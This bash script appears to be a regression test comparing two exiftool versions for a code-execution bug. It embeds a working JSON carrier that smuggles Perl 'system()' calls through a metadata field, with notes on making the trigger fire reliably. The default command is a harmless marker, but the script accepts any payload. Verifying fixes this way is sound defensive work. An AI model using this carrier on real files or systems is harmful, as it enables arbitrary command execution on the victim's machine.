#!/bin/bash
# CVE-2026-151084 pair test, two paths and two versions.
#
# Expectation table (measured 2026-12-17, exiftool 13.67 vs 13.68):
#
#   path / argv                                        13.67    13.68
#   read:  -struct -j evil.json                        fires*   silent   *carrier-dependent, not asserted
#   copy:  -all= -tagsFromFile @ -ImageDescription -   FIRES    silent     (pre-fix argv)
#   copy:  -api struct=0 -all= -tagsFromFile @ ... -   silent   silent     (workaround argv)
#   prestrip: -IPTC= -XMP= -                           silent   silent
#   fallback: -all= -                                  silent   silent
#
# Exit 0 when every row matches, 1 when a row differs, 2 when a version is missing.
# "pair dead" and "different bug" are different answers and neither is a pass.
set -u
# The trigger is probabilistic: Perl's per-process hash seed decides whether the poison
# entry is reached before the lookup fails. Measured on 13.67: 9/20 fires unseeded,
# 20/20 with a fixed seed. Without this the rig is flaky and a real bypass reads as silence.
export PERL_HASH_SEED=0
export PERL_PERTURB_KEYS=0
ET67=${ET67:-/downloads/et/exiftool-13.67/exiftool}
ET68=${ET68:-/downloads/et/exiftool-13.68/exiftool}
WORK=$(mktemp -d)
# Fixed marker path, not $WORK: the payload string is part of the carrier, and changing it
# changes Perl hash ordering and with it whether the trigger fires at all.
MARK=${MARK:-/tmp/exiflab-pair/PWN}
mkdir -p "$(dirname "$MARK")"
PAYLOAD=${1:-}

[ -x "$ET67" ] || { echo "missing $ET67"; exit 2; }
[ -x "$ET68" ] || { echo "missing $ET68"; exit 2; }
# A pair test against one build proves nothing: comparing a build to itself always passes.
if [ "$ET67" -ef "$ET68" ]; then
  echo "ET67 and ET68 are the same file: this is not a pair"; exit 2
fi

if [ -z "$PAYLOAD" ]; then
  # The Perl must be DOUBLE-quoted inside the JSON: system(\"...\") fires, system('...') does not.
  # The carrier must be written with printf: echo collapses the \" escapes and kills the payload.
  PAYLOAD=$(printf '{"adjustmentsSettingsStatisticsLightMap":{"X":{"ValueConv":"system(\\"%s\\")"}}}' "touch $MARK")
fi
printf '%s' "$PAYLOAD" > "$WORK/evil.json"
cp /tmp/exiflab/base.jpg "$WORK/base.jpg" 2>/dev/null || printf '\xff\xd8\xff\xd9' > "$WORK/base.jpg"

fire() { # et ; argv... -> yes|no
  local et="$1"; shift
  rm -f "$MARK"
  "$@" >/dev/null 2>&1
  if [ -e "$MARK" ]; then echo yes; else echo no; fi
}

info() { # label et argv... ; printed, never asserted (carrier-dependent, see header)
  local label="$1" et="$2"; shift 2
  local got; got=$(fire "$et" "$@")
  printf '  %-52s %-8s (informational)\n' "$label" "$got"
}

row() { # label et expected_yes_no argv...
  local label="$1" et="$2" want="$3"; shift 3
  local got; got=$(fire "$et" "$@")
  local ok="OK"; [ "$got" != "$want" ] && ok="MISMATCH"
  printf '  %-52s %-8s want %-3s %s\n' "$label" "$got" "$want" "$ok"
  [ "$got" = "$want" ] || rc=1
}

rc=0
echo "payload: $PAYLOAD"
for ET in "$ET67" "$ET68"; do
  v=$(basename "$(dirname "$ET")")
  echo "== exiftool $v =="
  if [ "$v" = "exiftool-13.67" ]; then
    info "read: -struct -j" "$ET" -q -struct -j "$WORK/evil.json"
    row "copy pre-fix argv (no struct=0)" "$ET" yes bash -c "\"$ET\" -q -all= -tagsFromFile @ -ImageDescription - < \"$WORK/evil.json\""
    row "prestrip -IPTC= -XMP=" "$ET" no bash -c "\"$ET\" -q -IPTC= -XMP= - < \"$WORK/evil.json\""
    row "fallback -all=" "$ET" no bash -c "\"$ET\" -q -all= - < \"$WORK/evil.json\""
  else
    info "read: -struct -j" "$ET" -q -struct -j "$WORK/evil.json"
    row "copy pre-fix argv (no struct=0)" "$ET" no bash -c "\"$ET\" -q -all= -tagsFromFile @ -ImageDescription - < \"$WORK/evil.json\""
  fi
  row "copy: workaround argv (-api struct=0)" "$ET" no bash -c "\"$ET\" -q -api struct=0 -all= -tagsFromFile @ -ImageDescription - < \"$WORK/evil.json\""
done

rm -rf "$WORK"
if [ $rc -eq 0 ]; then echo "PAIR OK: every row matched"; else echo "PAIR MISMATCH: read the MISMATCH rows"; fi
exit $rc
